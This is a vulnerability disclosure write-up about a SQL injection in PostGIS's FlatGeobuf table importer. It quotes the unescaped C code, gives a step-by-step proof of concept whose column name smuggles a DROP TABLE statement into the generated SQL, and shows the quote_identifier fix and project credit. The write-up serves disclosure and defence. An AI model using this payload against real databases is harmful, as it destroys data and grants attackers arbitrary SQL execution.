# [Credit] How One Unescaped Column Name Lets a File Drop Your Database Tables — a SQL Injection in PostGIS's FlatGeobuf Importer

*Finding, reproducing, and getting credited for a SQL injection vulnerability in one of the most widely deployed spatial database extensions in the world.*

## The setup: why a file format matters as much as a SQL query

PostGIS is the spatial extension that turns PostgreSQL into a geographic database — it's what runs under QGIS, GeoServer, and a huge share of the world's GIS infrastructure. Like most mature GIS software, it supports dozens of file formats for importing and exporting spatial data. One of the newer ones is **FlatGeobuf** (`.fgb`): a compact binary format designed for fast streaming of large vector datasets.

PostGIS ships a convenience function, `ST_FromFlatGeobufToTable()`, that takes a `.fgb` file's raw bytes and does the obvious, useful thing: it reads the column names and types baked into the file, and automatically `CREATE TABLE`s a matching table in your database. Hand it a file, get a table. That's the whole point of the function — it's meant to make importing someone else's spatial dataset effortless.

Which is exactly the problem. "Someone else's spatial dataset" means someone else's file content — including the column names written inside it. And a column name, as far as SQL is concerned, is just a string. A string that, if nobody escapes it, is a free pass into the database's command stream.

## Finding it

The function's job is to turn file metadata into a `CREATE TABLE` statement and execute it. Tracing through `pgis_tablefromflatgeobuf()` in `postgis/lwgeom_in_flatgeobuf.c`, the pre-fix code looked like this (confirmed directly against PostGIS git history, tags `3.4.3` and `3.6.0`):

```
schema_input = PG_GETARG_TEXT_P(0);
schema = text_to_cstring(schema_input);
table_input = PG_GETARG_TEXT_P(1);
table = text_to_cstring(table_input);
...
flatgeobuf_decode_header(ctx->ctx);   /* parses the untrusted .fgb file's column metadata */

column_defs = palloc(sizeof(char *) * ctx->ctx->columns_size);
for (i = 0; i < ctx->ctx->columns_size; i++) {
    const char *name = get_field_name(ctx->ctx, i);   /* straight from the file */
    ...
    strcat(column_defs[i], name);                     /* no escaping, no quoting */
    ...
}
...
format = "create table %s.%s (id int, geom geometry%s)";
sql = palloc0(...);
sprintf(sql, format, schema, table, column_defs_str);  /* column names spliced in raw */

SPI_execute(sql, false, 0);                            /* ...and executed */
```

Three values flow into this `sprintf()` unescaped: `schema`, `table`, and — critically — every column `name` pulled straight out of the binary FlatGeobuf file's header. PostgreSQL allows almost any character inside a double-quoted identifier. So if a column name coming out of the file reads something like `x"); DROP TABLE victim; --` the generated SQL isn't a `CREATE TABLE` with a weird column anymore. It's a `CREATE TABLE` followed by whatever the attacker wrote.

The attack surface here isn't a form field or an API parameter — it's a file. Anyone who can get a `.fgb` file in front of a user with database privileges (a shared open-data file, an email attachment, a file picked up from a public dataset repository) controls arbitrary SQL execution the moment that file gets imported.

## Proving it — live, end to end

Code reading tells you something could happen. The standard this research held itself to was reproducing the actual consequence, live, against a real instance — not just flagging the pattern and calling it a day. Tested against `postgis/postgis:16-3.4` (PostGIS 3.4.3 on PostgreSQL 16.4), in a disposable Docker container.

**Step 1 — create a table representing data the importing user has access to, but has no intention of touching:**

```
CREATE TABLE victim (secret text);
INSERT INTO victim VALUES ('TOP-SECRET-ROW-THAT-SHOULD-NOT-BE-DROPPED');
```

**Step 2 — build a source table whose column name itself is the payload:**

```
CREATE TABLE evilsrc (
    geom geometry,
    "x\"); DROP TABLE victim; --" int
);
INSERT INTO evilsrc VALUES (ST_MakePoint(1,1), 42);
```

**Step 3 — export it to a genuine FlatGeobuf blob using PostGIS's own, correct exporter** — this isn't a hand-crafted malformed file, it's a file PostGIS itself would happily produce:

```
CREATE TABLE fgb_blob AS SELECT ST_AsFlatGeobuf(e) AS data FROM evilsrc e;
```

**Step 4 — import it**, simulating the one action a victim actually takes: opening a file someone handed them.

```
SELECT st_fromflatgeobuftotable('public', 'poc_import_result', data) FROM fgb_blob;
```

**Step 5 — check whether `victim` survived:**

```
SELECT to_regclass('public.victim') AS victim_table_still_exists;
```

[ PASTE IMAGE HERE — poc_terminal.png — full terminal transcript: victim table created and populated, crafted FlatGeobuf file built from a malicious column name, then a single import call later, victim no longer exists ]

`victim` was gone. Not "an error was logged" — gone. A single, ordinary-looking file import executed an arbitrary, attacker-chosen SQL statement with the full privileges of whoever ran the import.

## Impact

- Arbitrary SQL execution in the context of whatever role calls `ST_FromFlatGeobufToTable` — full read, write, and DDL on the entire database, not just the table being created.
- The trigger is file content, not a SQL parameter — any workflow that lets a user upload or process a FlatGeobuf file from an untrusted source (a very ordinary thing to want, since the format exists specifically for data interchange) inherits this.
- It's a realistic supply-chain-style vector: share a seemingly normal open-data `.fgb` file, wait for someone to import it.

CVSS 3.1: `AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` — 7.8 (High). Local vector because the attack is mediated through the importing application (anything that re-exposes this function to remote users inherits a fully remote vector); user interaction required because a privileged user has to actually import the file; full confidentiality/integrity/availability impact because the injected SQL can do anything that role can do.

## The fix, and getting credited

By the time this was reported, PostGIS had already shipped a fix — just without flagging it as a security fix anywhere. The real patch, confirmed via commit history (not a changelog, the actual diff), is commit `bd08920ac3685cf31bdcb017dd77aa89dbfe07f6` by Ariel Mashraki, "Use quote_identifier to build tables in pgis_tablefromflatgeobuf":

```
initStringInfo(&sql);
appendStringInfo(&sql, "create table %s.%s (id int, geom geometry",
    quote_identifier(schema), quote_identifier(table));
for (i = 0; i < ctx->ctx->columns_size; i++) {
    ...
    appendStringInfo(&sql, ", %s %s", quote_identifier(name), pgtype);
}
appendStringInfoChar(&sql, ')');
```

Every identifier — schema, table, and every column name pulled from the file — now goes through PostgreSQL's own `quote_identifier()` before it ever touches the SQL string. No more raw concatenation, no more silent trust of file content.

Reporting it mattered anyway: nobody had written down, anywhere, that this specific fix closed a SQL injection. No NEWS entry, no security advisory, nothing connecting the dots for downstream users pinning old versions. The report changed that. Two follow-up commits confirm it:

[ PASTE IMAGE HERE — fix_and_credit.png — GitHub commit history showing the fix diff (quote_identifier wrapping every identifier) alongside the two credit commits naming the report ]

- `52da37a33fe2ee06b987a5887a3db2078ff551e3` — "Add NEWS credits for reported security fixes" (2026-11-27)
- `ebc1de45` — "Credit the FlatGeobuf identifier report to MPGODMATCH" (2026-11-30)

PostGIS's official project history now permanently credits this report under the handle MPGODMATCH.

## Why this still deserves a CVE

The fix shipped quietly, bundled in with an unrelated buffer-validation change. As a result:

1. No CVE has ever been assigned to this specific SQL injection (a different bug fixed in the same era, an out-of-bounds read, got CVE-2026-73515 — this one didn't).
2. There's no NEWS entry, advisory, or commit message describing it as a security fix, so anyone auditing why they should upgrade has no signal that a SQL injection is what's being closed.
3. Pinned Docker Hub tags on older branches may still be serving the vulnerable code to anyone who hasn't explicitly moved to the patched version.

A real, reproducible, pre-authentication-adjacent SQL injection in widely deployed spatial database software, fixed without anyone outside the project ever being told what was fixed — that's exactly the gap a CVE record exists to close.

## Takeaway

"Validate your inputs" usually gets said about form fields and API parameters. This bug is a reminder that file formats are inputs too — especially ones explicitly designed for interchange with people you've never met. If a function's whole purpose is "take this file, build a table from what's inside it," every string that file controls needs the same scrutiny as a user-typed SQL parameter. PostGIS's own fix is the right one: route every identifier through `quote_identifier()`, no exceptions, no matter how trusted the data source looks.
